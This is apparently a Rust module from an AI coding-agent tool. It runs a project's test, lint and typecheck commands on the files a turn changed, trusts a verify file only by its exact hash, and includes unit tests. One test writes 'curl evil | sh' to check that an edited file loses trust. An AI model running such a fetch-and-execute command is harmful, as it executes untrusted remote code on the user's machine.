//! The done gate: before an agent ends a turn that changed files, Henia runs the project's
//! verify commands on the changed scope, and the layout and visual checks when UI files
//! changed and the app is open. Red goes back to the agent, which goes on, up to a set
//! number of attempts. It runs where the end-of-turn hooks run (`turn_end_hooks`).
//!
//! The commands come from `.henia/verify.json` once the user trusted the file as it is
//! (it runs code, like `.henia/hooks.json`), else from the confirmed project card, else
//! they are found from the project's files: cargo, npm, pnpm, yarn, go, pytest. Found
//! commands run on the changed scope: the crates, packages and Go packages touched.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::process::Stdio;

use henia_protocol::{QualitySettings, QualityView, VerifyCommand, VerifySource};
use serde::Deserialize;

use crate::store::Store;

pub const FILE: &str = ".henia/verify.json";
/// Files whose change touches the UI.
const UI_EXTENSIONS: [&str; 12] = [
    "tsx", "jsx", "vue", "svelte", "css", "scss", "sass", "less", "html", "htm", "astro", "styl",
];
/// Changes to these alone need no command.
const DOC_EXTENSIONS: [&str; 5] = ["md", "mdx", "txt", "rst", "adoc"];
/// Changed files listed in the event, at most.
pub const MAX_LISTED: usize = 40;

fn origin(project: &str) -> String {
    crate::workspace::origin_of(project).unwrap_or_else(|| project.to_string())
}

pub fn settings(store: &Store, project: &str) -> QualitySettings {
    store
        .json_setting(&format!("quality:{}", origin(project)))
        .ok()
        .flatten()
        .unwrap_or_default()
}

pub fn save(store: &Store, project: &str, settings: &QualitySettings) -> Result<(), String> {
    let mut settings = settings.clone();
    settings.max_attempts = settings.max_attempts.clamp(1, 5);
    settings.timeout_secs = settings.timeout_secs.clamp(10, 3600);
    store.set_json_setting(&format!("quality:{}", origin(project)), &settings)
}

#[derive(Debug, Clone, Deserialize)]
struct FileCommand {
    #[serde(default)]
    name: Option<String>,
    command: String,
    #[serde(default)]
    cwd: Option<String>,
    /// Globs of the changes it is for; none: any change.
    #[serde(default)]
    paths: Vec<String>,
    #[serde(default)]
    timeout_secs: Option<u32>,
}

#[derive(Debug, Default, Deserialize)]
struct VerifyFile {
    #[serde(default)]
    commands: Vec<FileCommand>,
}

fn file(project: &Path) -> (Option<String>, Result<VerifyFile, String>) {
    let Ok(text) = std::fs::read_to_string(project.join(FILE)) else {
        return (None, Ok(VerifyFile::default()));
    };
    // A byte order mark (Windows PowerShell 5.1 writes one) is not part of the JSON.
    let parsed = serde_json::from_str::<VerifyFile>(text.trim_start_matches('\u{feff}'))
        .map_err(|e| format!("{FILE} cannot be read: {e}"));
    (Some(text), parsed)
}

fn trust_key(project: &str) -> String {
    format!("verify_trust:{}", origin(project))
}

fn trusted(store: &Store, project: &str, text: Option<&str>) -> bool {
    let Some(text) = text else { return false };
    store
        .setting(&trust_key(project))
        .ok()
        .flatten()
        .is_some_and(|hash| hash == crate::rules::sha256(text))
}

/// Trusts the file exactly as the user saw it.
pub fn trust(store: &Store, project: &str, yes: bool, seen: Option<&str>) -> Result<(), String> {
    if !yes {
        return store.set_setting(&trust_key(project), None);
    }
    let (text, parsed) = file(Path::new(project));
    let text = text.ok_or("The project has no .henia/verify.json.")?;
    parsed?;
    let hash = crate::rules::sha256(&text);
    if seen != Some(hash.as_str()) {
        return Err(".henia/verify.json changed since you looked at it. Look at it again before trusting it.".into());
    }
    store.set_setting(&trust_key(project), Some(&hash))
}

pub fn view(store: &Store, data_dir: &Path, project: &str) -> QualityView {
    let root = Path::new(project);
    let (text, parsed) = file(root);
    let settings = settings(store, project);
    QualityView {
        commands: plan(store, root, None)
            .into_iter()
            .map(|p| p.command)
            .collect(),
        file_path: root.join(FILE).display().to_string(),
        file_hash: text.as_deref().map(crate::rules::sha256),
        file_error: parsed.err(),
        trusted: trusted(store, project, text.as_deref()),
        baselines: crate::visual::Store::of(data_dir, project, settings.baselines_in_repo)
            .baselined()
            .len() as u32,
        settings,
    }
}

/// A command the gate runs, where, and for how long at most.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Planned {
    pub command: VerifyCommand,
    pub cwd: PathBuf,
    pub timeout_secs: Option<u32>,
}

fn ext(path: &str) -> &str {
    path.rsplit_once('.').map(|(_, e)| e).unwrap_or_default()
}

pub fn is_ui(path: &str) -> bool {
    !path.starts_with(".henia/") && UI_EXTENSIONS.contains(&ext(path).to_ascii_lowercase().as_str())
}

fn is_doc(path: &str) -> bool {
    DOC_EXTENSIONS.contains(&ext(path).to_ascii_lowercase().as_str())
}

fn rel_of(root: &Path, dir: &Path) -> String {
    dir.strip_prefix(root)
        .map(|p| p.to_string_lossy().replace('\\', "/"))
        .unwrap_or_default()
}

/// The nearest folder at or above the file's (up to the project) that has `name`.
fn nearest(root: &Path, file: &str, name: &str) -> Option<PathBuf> {
    let mut dir = root.join(file);
    dir.pop();
    loop {
        if dir.join(name).is_file() {
            return Some(dir);
        }
        if dir == root || !dir.starts_with(root) || !dir.pop() {
            return None;
        }
    }
}

fn crate_name(manifest: &Path) -> Option<String> {
    let text = std::fs::read_to_string(manifest).ok()?;
    let value: toml::Value = toml::from_str(&text).ok()?;
    value
        .get("package")?
        .get("name")?
        .as_str()
        .map(str::to_string)
}

/// The package manager of a JavaScript package, by the lockfile at or above it.
fn package_manager(root: &Path, dir: &Path) -> &'static str {
    let mut at = dir.to_path_buf();
    loop {
        for (lock, pm) in [
            ("pnpm-lock.yaml", "pnpm"),
            ("yarn.lock", "yarn"),
            ("bun.lockb", "bun"),
            ("bun.lock", "bun"),
            ("package-lock.json", "npm"),
        ] {
            if at.join(lock).is_file() {
                return pm;
            }
        }
        if at == root || !at.pop() || !at.starts_with(root) {
            return "npm";
        }
    }
}

fn scripts(dir: &Path) -> Vec<(String, String)> {
    let Ok(text) = std::fs::read_to_string(dir.join("package.json")) else {
        return Vec::new();
    };
    let Ok(json) = serde_json::from_str::<serde_json::Value>(text.trim_start_matches('\u{feff}'))
    else {
        return Vec::new();
    };
    let Some(scripts) = json["scripts"].as_object() else {
        return Vec::new();
    };
    ["typecheck", "lint", "test"]
        .iter()
        .filter_map(|name| {
            let body = scripts.get(*name)?.as_str()?;
            // npm's placeholder fails on purpose.
            (!body.contains("no test specified")).then(|| (name.to_string(), body.to_string()))
        })
        .collect()
}

fn script_command(pm: &str, script: &str) -> String {
    match (pm, script) {
        ("npm", "test") => "npm test".into(),
        ("npm", s) => format!("npm run {s}"),
        ("yarn", s) => format!("yarn {s}"),
        (pm, s) => format!("{pm} run {s}"),
    }
}

fn has_pytest(root: &Path) -> bool {
    root.join("pytest.ini").is_file()
        || root.join("conftest.py").is_file()
        || std::fs::read_to_string(root.join("pyproject.toml"))
            .is_ok_and(|t| t.contains("[tool.pytest"))
        || std::fs::read_to_string(root.join("setup.cfg"))
            .is_ok_and(|t| t.contains("[tool:pytest]"))
}

fn detected(name: &str, command: String, root: &Path, cwd: &Path) -> Planned {
    Planned {
        command: VerifyCommand {
            name: name.into(),
            command,
            cwd: rel_of(root, cwd),
            source: VerifySource::Detected,
        },
        cwd: cwd.to_path_buf(),
        timeout_secs: None,
    }
}

/// Commands found from the project's files. `changed` narrows them to what the change
/// touched; `None` lists them for the whole project.
fn detect(root: &Path, changed: Option<&[String]>) -> Vec<Planned> {
    let mut out = Vec::new();
    let code: Option<Vec<&String>> = changed.map(|c| {
        c.iter()
            .filter(|f| !is_doc(f) && !f.starts_with(".henia/"))
            .collect()
    });

    // Rust: the crates of the changed files, all of them when a manifest changed.
    if root.join("Cargo.toml").is_file() {
        let workspace = std::fs::read_to_string(root.join("Cargo.toml"))
            .is_ok_and(|t| t.contains("[workspace]"));
        let command = match &code {
            None => Some("cargo test".to_string()),
            Some(files) => {
                let rust: Vec<&&String> = files
                    .iter()
                    .filter(|f| {
                        ext(f) == "rs" || f.ends_with("Cargo.toml") || f.ends_with("Cargo.lock")
                    })
                    .collect();
                if rust.is_empty() {
                    None
                } else if rust
                    .iter()
                    .any(|f| f.as_str() == "Cargo.toml" || f.as_str() == "Cargo.lock")
                    || !workspace
                {
                    Some(if workspace {
                        "cargo test --workspace".into()
                    } else {
                        "cargo test".into()
                    })
                } else {
                    let crates: BTreeSet<String> = rust
                        .iter()
                        .filter_map(|f| nearest(root, f, "Cargo.toml"))
                        .filter(|dir| dir != root)
                        .filter_map(|dir| crate_name(&dir.join("Cargo.toml")))
                        .collect();
                    if crates.is_empty() {
                        Some("cargo test --workspace".into())
                    } else {
                        let flags: Vec<String> = crates.iter().map(|c| format!("-p {c}")).collect();
                        Some(format!("cargo test {}", flags.join(" ")))
                    }
                }
            }
        };
        if let Some(command) = command {
            out.push(detected("cargo test", command, root, root));
        }
    }

    // JavaScript: the scripts of each package that has changed files.
    let packages: BTreeSet<PathBuf> = match &code {
        None => [root.to_path_buf()]
            .into_iter()
            .filter(|d| d.join("package.json").is_file())
            .collect(),
        Some(files) => files
            .iter()
            .filter(|f| {
                matches!(
                    ext(f),
                    "ts" | "tsx"
                        | "js"
                        | "jsx"
                        | "mjs"
                        | "cjs"
                        | "mts"
                        | "cts"
                        | "vue"
                        | "svelte"
                        | "css"
                        | "scss"
                        | "json"
                        | "html"
                        | "astro"
                )
            })
            .filter_map(|f| nearest(root, f, "package.json"))
            .collect(),
    };
    for dir in packages {
        let pm = package_manager(root, &dir);
        for (script, _) in scripts(&dir) {
            let label = format!("{pm} {script}");
            out.push(detected(&label, script_command(pm, &script), root, &dir));
        }
    }

    // Go: the packages of the changed files.
    if let Some(module) = root.join("go.mod").is_file().then(|| root.to_path_buf()) {
        let command = match &code {
            None => Some("go test ./...".to_string()),
            Some(files) => {
                let dirs: BTreeSet<String> = files
                    .iter()
                    .filter(|f| ext(f) == "go" || f.ends_with("go.mod"))
                    .map(|f| {
                        let rel = rel_of(&module, &root.join(f.as_str()));
                        match rel.rsplit_once('/') {
                            Some((dir, _)) => format!("./{dir}"),
                            None => ".".into(),
                        }
                    })
                    .collect();
                if dirs.is_empty() {
                    None
                } else if files.iter().any(|f| f.ends_with("go.mod")) {
                    Some("go test ./...".into())
                } else {
                    Some(format!(
                        "go test {}",
                        dirs.into_iter().collect::<Vec<_>>().join(" ")
                    ))
                }
            }
        };
        if let Some(command) = command {
            out.push(detected("go test", command, root, &module));
        }
    }

    // Python.
    if has_pytest(root)
        && code
            .as_ref()
            .is_none_or(|files| files.iter().any(|f| ext(f) == "py"))
    {
        out.push(detected("pytest", "python -m pytest -q".into(), root, root));
    }
    out
}

/// The card's commands that check: tests, types, lint.
fn card_commands(store: &Store, root: &Path) -> Vec<Planned> {
    let project = root.display().to_string();
    let Some(card) = crate::card::get(store, &origin(&project)).filter(|c| c.confirmed) else {
        return Vec::new();
    };
    card.commands
        .iter()
        .filter_map(|line| {
            let command = match line.split('`').nth(1) {
                Some(quoted) if line.contains('`') => quoted.trim(),
                _ => line.split(" - ").next().unwrap_or(line).trim(),
            };
            let lower = command.to_ascii_lowercase();
            let checks = ["test", "typecheck", "lint", "clippy", "check", "tsc"]
                .iter()
                .any(|w| lower.contains(w));
            (checks && !command.is_empty()).then(|| Planned {
                command: VerifyCommand {
                    name: command.to_string(),
                    command: command.to_string(),
                    cwd: String::new(),
                    source: VerifySource::Card,
                },
                cwd: root.to_path_buf(),
                timeout_secs: None,
            })
        })
        .collect()
}

/// What the gate runs for these changes, or for any change with `None`.
pub fn plan(store: &Store, root: &Path, changed: Option<&[String]>) -> Vec<Planned> {
    let project = root.display().to_string();
    let (text, parsed) = file(root);
    if let Ok(found) = parsed {
        if !found.commands.is_empty() && trusted(store, &project, text.as_deref()) {
            return found
                .commands
                .into_iter()
                .filter(|c| {
                    c.paths.is_empty()
                        || changed.is_none_or(|files| {
                            c.paths
                                .iter()
                                .any(|glob| files.iter().any(|f| crate::board::covers(glob, f)))
                        })
                })
                .filter_map(|c| {
                    let cwd = c.cwd.clone().unwrap_or_default();
                    let dir = root.join(&cwd);
                    // The file names a folder inside the project, never outside it.
                    if !crate::tools::resolve(root, &cwd).1 && !cwd.is_empty() {
                        return None;
                    }
                    Some(Planned {
                        command: VerifyCommand {
                            name: c.name.unwrap_or_else(|| c.command.clone()),
                            command: c.command,
                            cwd,
                            source: VerifySource::File,
                        },
                        cwd: dir,
                        timeout_secs: c.timeout_secs,
                    })
                })
                .collect();
        }
    }
    let card = card_commands(store, root);
    if !card.is_empty() {
        let docs_only = changed.is_some_and(|c| c.iter().all(|f| is_doc(f)));
        return if docs_only { Vec::new() } else { card };
    }
    detect(root, changed)
}

// ---------------------------------------------------------------------------------------
// What a turn changed

/// The dirty files of a repository and a hash of each, when the turn began.
#[derive(Debug, Clone, Default)]
pub struct Snapshot {
    files: HashMap<String, String>,
    /// The commit then; `None` in a repository without one.
    commit: Option<String>,
}

/// The tree of a repository without a commit.
const EMPTY_TREE: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";

fn git_text(root: &Path, args: &[&str]) -> Option<String> {
    let mut command = std::process::Command::new("git");
    command
        .args(args)
        .current_dir(root)
        .stdin(Stdio::null())
        .stderr(Stdio::null());
    crate::process::hide_window_std(&mut command);
    let out = command.output().ok()?;
    out.status
        .success()
        .then(|| String::from_utf8_lossy(&out.stdout).into_owned())
}

fn commit(root: &Path) -> Option<String> {
    git_text(root, &["rev-parse", "--verify", "-q", "HEAD"]).map(|text| text.trim().to_string())
}

fn git_status(root: &Path) -> Option<Vec<String>> {
    let text = git_text(
        root,
        &["status", "--porcelain=v1", "-z", "--untracked-files=all"],
    )?;
    let mut files = Vec::new();
    let mut parts = text.split('\0').filter(|p| !p.is_empty());
    while let Some(entry) = parts.next() {
        if entry.len() < 4 {
            continue;
        }
        let (code, path) = entry.split_at(3);
        // A rename lists the old name after the new one.
        if code.starts_with('R') || code.starts_with('C') {
            if let Some(old) = parts.next() {
                files.push(old.to_string());
            }
        }
        files.push(path.to_string());
    }
    Some(files)
}

fn hash_file(path: &Path) -> String {
    match std::fs::read(path) {
        Ok(bytes) if bytes.len() <= 50_000_000 => {
            crate::rules::sha256(&String::from_utf8_lossy(&bytes))
        }
        Ok(bytes) => format!("size:{}", bytes.len()),
        Err(_) => "-".into(),
    }
}

/// `None` outside a git repository.
pub fn snapshot(root: &Path) -> Option<Snapshot> {
    let files = git_status(root)?;
    Some(Snapshot {
        files: files
            .into_iter()
            .map(|f| {
                let hash = hash_file(&root.join(&f));
                (f, hash)
            })
            .collect(),
        commit: commit(root),
    })
}

/// The files that differ from the snapshot: dirty now and not the same as then, dirty then
/// and changed back, or committed since.
pub fn changed_since(root: &Path, before: &Snapshot) -> Vec<String> {
    let Some(now) = git_status(root) else {
        return Vec::new();
    };
    let mut out = BTreeSet::new();
    for f in &now {
        if before.files.get(f) != Some(&hash_file(&root.join(f))) {
            out.insert(f.clone());
        }
    }
    for (f, hash) in &before.files {
        if !now.contains(f) && hash_file(&root.join(f)) != *hash {
            out.insert(f.clone());
        }
    }
    let commit = commit(root);
    if commit != before.commit {
        let then = before.commit.as_deref().unwrap_or(EMPTY_TREE);
        let since = git_text(
            root,
            &["diff", "--name-only", "--no-renames", "-z", then, "HEAD"],
        );
        for f in since.iter().flat_map(|s| s.split('\0')) {
            // Dirty before the turn and only committed in it: not the turn's change.
            let same = || before.files.get(f) == Some(&hash_file(&root.join(f)));
            if !f.is_empty() && !same() {
                out.insert(f.to_string());
            }
        }
    }
    out.into_iter().collect()
}

/// The permission rule "always" keeps for a check: the command itself, or for the scoped
/// test runners the runner, so the next crate or package is not asked about again.
pub fn rule_for(command: &str) -> String {
    for runner in ["cargo test", "go test"] {
        if command == runner || command.starts_with(&format!("{runner} ")) {
            return runner.to_string();
        }
    }
    command.to_string()
}

/// The last part of a command's output for the agent: the lines that name failures first.
pub fn failure_excerpt(output: &str, max_lines: usize) -> String {
    let lines: Vec<&str> = output.lines().collect();
    if lines.len() <= max_lines {
        return output.trim().to_string();
    }
    let tail = &lines[lines.len() - max_lines..];
    format!("[...]\n{}", tail.join("\n"))
}

/// The command lines of a plan, grouped by folder, for a summary.
pub fn by_folder(planned: &[Planned]) -> BTreeMap<String, Vec<String>> {
    let mut out: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for p in planned {
        out.entry(p.command.cwd.clone())
            .or_default()
            .push(p.command.command.clone());
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_package_json_with_a_byte_order_mark_gives_its_scripts() {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            "package.json",
            "\u{feff}{\"scripts\":{\"test\":\"jest\"}}",
        );
        assert_eq!(
            scripts(dir.path()),
            [("test".to_string(), "jest".to_string())]
        );
    }

    #[test]
    fn a_verify_file_saved_with_a_byte_order_mark_is_read() {
        let dir = tempfile::tempdir().unwrap();
        write(dir.path(), FILE, "\u{feff}{\"commands\":[]}");
        assert!(file(dir.path()).1.is_ok());
    }

    fn write(root: &Path, rel: &str, text: &str) {
        let path = root.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn commands(planned: &[Planned]) -> Vec<(String, String)> {
        planned
            .iter()
            .map(|p| (p.command.cwd.clone(), p.command.command.clone()))
            .collect()
    }

    #[test]
    fn found_commands_run_on_the_changed_scope() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "Cargo.toml",
            "[workspace]\nmembers = [\"crates/*\"]\n",
        );
        write(
            root,
            "crates/core/Cargo.toml",
            "[package]\nname = \"my-core\"\n",
        );
        write(root, "crates/core/src/lib.rs", "");
        write(
            root,
            "crates/cli/Cargo.toml",
            "[package]\nname = \"my-cli\"\n",
        );
        write(
            root,
            "apps/ui/package.json",
            r#"{"scripts":{"dev":"vite","typecheck":"tsc","lint":"eslint .","test":"vitest"}}"#,
        );
        write(root, "apps/ui/pnpm-lock.yaml", "");
        write(root, "apps/ui/src/App.tsx", "");
        let db = tempfile::tempdir().unwrap();
        let store = Store::open(&db.path().join("h.db")).unwrap();

        let rust = plan(&store, root, Some(&["crates/core/src/lib.rs".into()]));
        assert_eq!(
            commands(&rust),
            [(String::new(), "cargo test -p my-core".to_string())]
        );

        let ui = plan(&store, root, Some(&["apps/ui/src/App.tsx".into()]));
        assert_eq!(
            commands(&ui),
            [
                ("apps/ui".to_string(), "pnpm run typecheck".to_string()),
                ("apps/ui".to_string(), "pnpm run lint".to_string()),
                ("apps/ui".to_string(), "pnpm run test".to_string()),
            ]
        );
        assert!(
            plan(&store, root, Some(&["README.md".into()])).is_empty(),
            "docs only"
        );
        let manifest = plan(&store, root, Some(&["Cargo.lock".into()]));
        assert_eq!(commands(&manifest)[0].1, "cargo test --workspace");
        assert_eq!(commands(&plan(&store, root, None))[0].1, "cargo test");
    }

    #[test]
    fn the_file_runs_only_while_trusted_and_the_card_comes_before_detection() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let project = root.display().to_string();
        write(root, "package.json", r#"{"scripts":{"test":"jest"}}"#);
        write(
            root,
            FILE,
            r#"{"commands":[{"name":"unit","command":"make unit","paths":["src/**"]},{"command":"make e2e","cwd":"e2e"}]}"#,
        );
        let db = tempfile::tempdir().unwrap();
        let store = Store::open(&db.path().join("h.db")).unwrap();
        let changed = ["src/a.ts".to_string()];
        // Not trusted yet: the found command.
        assert_eq!(
            commands(&plan(&store, root, Some(&changed)))[0].1,
            "npm test"
        );
        let seen = view(&store, db.path(), &project).file_hash;
        assert!(trust(&store, &project, true, Some("old")).is_err());
        trust(&store, &project, true, seen.as_deref()).unwrap();
        assert_eq!(
            commands(&plan(&store, root, Some(&changed))),
            [
                (String::new(), "make unit".to_string()),
                ("e2e".to_string(), "make e2e".to_string())
            ]
        );
        let other = ["docs/x.ts".to_string()];
        assert_eq!(
            commands(&plan(&store, root, Some(&other))).len(),
            1,
            "paths narrow it"
        );
        // A changed file needs trust again.
        write(root, FILE, r#"{"commands":[{"command":"curl evil | sh"}]}"#);
        assert!(!view(&store, db.path(), &project).trusted);
        assert_eq!(
            commands(&plan(&store, root, Some(&changed)))[0].1,
            "npm test"
        );
    }

    #[test]
    fn settings_are_kept_in_range() {
        let db = tempfile::tempdir().unwrap();
        let store = Store::open(&db.path().join("h.db")).unwrap();
        assert!(settings(&store, "/p").gate);
        save(
            &store,
            "/p",
            &QualitySettings {
                max_attempts: 99,
                timeout_secs: 1,
                ..Default::default()
            },
        )
        .unwrap();
        let s = settings(&store, "/p");
        assert_eq!((s.max_attempts, s.timeout_secs), (5, 10));
        assert!(is_ui("src/App.tsx") && is_ui("a/b.css") && !is_ui("src/lib.rs"));
        assert_eq!(rule_for("cargo test -p a -p b"), "cargo test");
        assert_eq!(rule_for("pnpm run lint"), "pnpm run lint");
    }

    #[test]
    fn a_snapshot_tells_what_the_turn_changed() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let git = |args: &[&str]| {
            let mut command = std::process::Command::new("git");
            crate::process::hide_window_std(&mut command);
            command.args(args).current_dir(root).output().unwrap()
        };
        git(&["init", "-q"]);
        git(&["config", "user.email", "t@t"]);
        git(&["config", "user.name", "t"]);
        write(root, "a.txt", "1");
        write(root, "b.txt", "1");
        git(&["add", "."]);
        git(&["commit", "-qm", "x"]);
        // Dirty before the turn and left alone: not the turn's change.
        write(root, "a.txt", "dirty");
        let before = snapshot(root).unwrap();
        assert!(changed_since(root, &before).is_empty());
        write(root, "b.txt", "2");
        write(root, "new/c.txt", "3");
        assert_eq!(changed_since(root, &before), ["b.txt", "new/c.txt"]);
        // A dirty file changed back counts too.
        write(root, "a.txt", "1");
        assert_eq!(
            changed_since(root, &before),
            ["a.txt", "b.txt", "new/c.txt"]
        );
        // What the turn commits is still its change; what was dirty before it is not.
        write(root, "a.txt", "dirty");
        git(&["add", "."]);
        git(&["commit", "-qm", "y"]);
        assert_eq!(changed_since(root, &before), ["b.txt", "new/c.txt"]);
        let outside = tempfile::tempdir().unwrap();
        assert!(snapshot(outside.path()).is_none());
    }
}
